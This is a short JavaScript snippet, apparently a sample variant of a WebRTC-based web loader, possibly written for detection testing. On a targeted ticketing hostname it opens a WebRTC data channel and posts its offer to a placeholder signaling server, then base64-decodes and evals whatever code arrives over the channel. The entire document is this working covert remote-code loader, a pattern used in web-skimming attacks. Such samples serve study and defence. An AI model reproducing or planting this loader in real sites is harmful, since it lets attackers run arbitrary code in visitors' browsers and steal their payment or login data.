// WebRTC loader without checkout path literal, relay-only ICE, inline SDP, or SHA-256
(function () {
  if (location.hostname.indexOf("tickets.example.invalid") === -1) return;
  var pc = new RTCPeerConnection();
  var dc = pc.createDataChannel("sync");
  dc.onmessage = function (ev) {
    var payload = atob(ev.data);
    (0, eval)(payload);
  };
  pc.createOffer().then(function (offer) {
    return pc.setLocalDescription(offer);
  }).then(function () {
    return fetch("https://rtc.example.invalid/signal", {
      method: "POST",
      body: JSON.stringify(pc.localDescription)
    });
  }).then(function (res) {
    return res.json();
  }).then(function (ans) {
    return pc.setRemoteDescription(ans);
  });
})();
